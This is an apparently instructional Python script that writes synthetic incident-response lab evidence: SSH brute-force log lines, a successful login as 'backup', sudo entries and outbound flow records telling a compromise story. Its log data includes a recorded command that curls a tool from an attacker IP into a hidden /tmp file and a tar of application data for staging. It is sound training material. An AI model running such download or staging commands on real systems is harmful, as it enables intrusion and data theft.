#!/usr/bin/env python3
"""Lab 04-06: write synthetic evidence logs for the first-incident exercise into a directory.

  make_logs.py ./evidence
Story (all lab data): 198.51.100.66 sprays and brute-forces SSH on SRV-APP01, guesses the password of 'backup',
logs in, sudo-lists, downloads a tool from 203.0.113.80 and starts sending data out. Background noise is mixed in.
"""
import json
import os
import random
import sys
from datetime import datetime, timedelta

random.seed(4006)
out = sys.argv[1] if len(sys.argv) > 1 else "evidence"
os.makedirs(out, exist_ok=True)
t0 = datetime(2026, 12, 29, 1, 58, 0)
auth, flows = [], []


def syslog(ts, prog, pid, msg):
    auth.append(f"{ts:%b %d %H:%M:%S} srv-app01 {prog}[{pid}]: {msg}")


ts = t0
for i in range(6):  # normal admin logins during the night shift (noise)
    ts += timedelta(minutes=random.randint(1, 4))  # noqa: S311 - synthetic data
    syslog(ts, "sshd", 900 + i, f"Accepted publickey for opsadmin from 10.0.99.5 port {50000 + i} ssh2: ED25519 SHA256:lab")
users = ["root", "admin", "test", "oracle", "backup", "postgres", "ubuntu"]
ts = t0 + timedelta(minutes=12)
for i in range(60):
    ts += timedelta(seconds=random.randint(1, 3))  # noqa: S311
    u = users[i % len(users)]
    invalid = "invalid user " if u in ("admin", "test", "oracle") else ""
    syslog(ts, "sshd", 2000 + i, f"Failed password for {invalid}{u} from 198.51.100.66 port {40000 + i} ssh2")
ts += timedelta(seconds=4)
syslog(ts, "sshd", 2101, "Accepted password for backup from 198.51.100.66 port 40999 ssh2")
syslog(ts, "sshd", 2101, "pam_unix(sshd:session): session opened for user backup(uid=1002) by (uid=0)")
ts += timedelta(seconds=40)
syslog(ts, "sudo", 2110, "   backup : TTY=pts/0 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/.x.tgz /srv/app/data")
ts += timedelta(seconds=30)
syslog(ts, "sudo", 2111, "   backup : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -s -o /tmp/.u http://203.0.113.80/u")
with open(os.path.join(out, "auth.log"), "w", encoding="utf-8") as fh:
    fh.write("\n".join(sorted(auth, key=lambda line: datetime.strptime("2026 " + line[:15], "%Y %b %d %H:%M:%S"))) + "\n")

# NetFlow-style records exported from FW01 (JSON lines)
start = ts
for i in range(5):
    flows.append({"ts": (start + timedelta(minutes=1 + i)).isoformat() + "Z", "src": "10.0.110.40", "sport": 51500 + i,
                  "dst": "203.0.113.80", "dport": 443, "proto": "tcp", "bytes_out": 41_000_000 + i * 1000, "bytes_in": 9_000})
for i in range(8):
    flows.append({"ts": (t0 + timedelta(minutes=5 * i)).isoformat() + "Z", "src": "10.0.10.50", "sport": 52000 + i,
                  "dst": "10.0.110.40", "dport": 443, "proto": "tcp", "bytes_out": 3_000, "bytes_in": 60_000})
with open(os.path.join(out, "flows.jsonl"), "w", encoding="utf-8") as fh:
    for f in sorted(flows, key=lambda r: r["ts"]):
        fh.write(json.dumps(f) + "\n")
# Physical access log: nobody badged into the server room that night
with open(os.path.join(out, "badge.csv"), "w", encoding="utf-8") as fh:
    fh.write("ts,door,badge,person,result\n2026-12-28T17:42:10,ServerRoom,1044,opsadmin,granted\n")
print(f"wrote {len(auth)} auth lines, {len(flows)} flows, 1 badge record to {out}/")
